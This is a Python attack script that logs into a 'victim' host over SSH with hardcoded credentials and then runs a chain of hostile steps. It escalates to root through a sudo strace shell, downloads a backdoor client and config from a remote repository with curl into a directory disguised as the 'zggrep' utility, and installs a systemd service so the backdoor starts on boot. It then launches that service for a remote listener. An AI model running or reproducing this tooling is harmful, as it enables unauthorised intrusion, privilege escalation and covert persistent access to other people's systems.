# start_script.py
import paramiko, config, time

hostname = config.VICTIM_IP
port = 22
username = "user"
password = "hill"
repo_path = config.REPO_PATH

# Initialize the SSH client
client = paramiko.SSHClient()

# Automatically add the server's host key (useful for automation, though less strict)
client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

try:
    # Connect to the server
    client.connect(hostname, port=port, username=username, password=password)
    shell = client.invoke_shell()
    
    print("Connected to host")
    
    time.sleep(1)
    if shell.recv_ready():
        shell.recv(65535)
        
    # perform root escalation
    shell.send(b"sudo /bin/strace -o /dev/null /bin/bash -p\n")
        
    time.sleep(2)
    
    shell.send(b"cd ../../bin\n")
    time.sleep(1)
    
    shell.send(b"mkdir zggrep\n")
    time.sleep(1)
    
    shell.send(b"cd zggrep\n")   
    time.sleep(1)
    
    # get backdoor
    backdoor_link = f"{repo_path}/main/client.py\n"
    shell.send((f"curl -o zggrep.py {backdoor_link}").encode())
    print("Downloading backdoor...")
    time.sleep(1)
    output = ""
    while shell.recv_ready():
        output += shell.recv(4096).decode("utf-8")     
    print(output)
    
    # get config
    config_link = f"{repo_path}/main/config.py\n"
    shell.send((f"curl -O {config_link}").encode())
    print("Downloading config file...")
    time.sleep(1)
    output = ""
    while shell.recv_ready():
        output += shell.recv(4096).decode("utf-8")     
    print(output)   
    
    service_link = f"{repo_path}/main/persist.service\n"
    shell.send((f"sudo curl -fsSL -o /etc/systemd/system/zggrep.service {service_link}").encode())
    print("Downloading service job file...")
    time.sleep(1)
    output = ""
    while shell.recv_ready():
        output += shell.recv(4096).decode("utf-8")     
    print(output)
    
    # add client connection to run on boot
    shell.send(b"sudo systemctl daemon-reload\n")
    shell.send(b"sudo systemctl enable zggrep.service\n")
    
    # run payload
    shell.send(b"sudo systemctl start zggrep.service\n")
    shell.send(b"journalctl -u zggrep --no-pager\n")
    
    print("Payload has run, use the listening terminal to access host. Ending start script.")
    
finally:
    # close the connection
    shell.close()
    client.close()
    

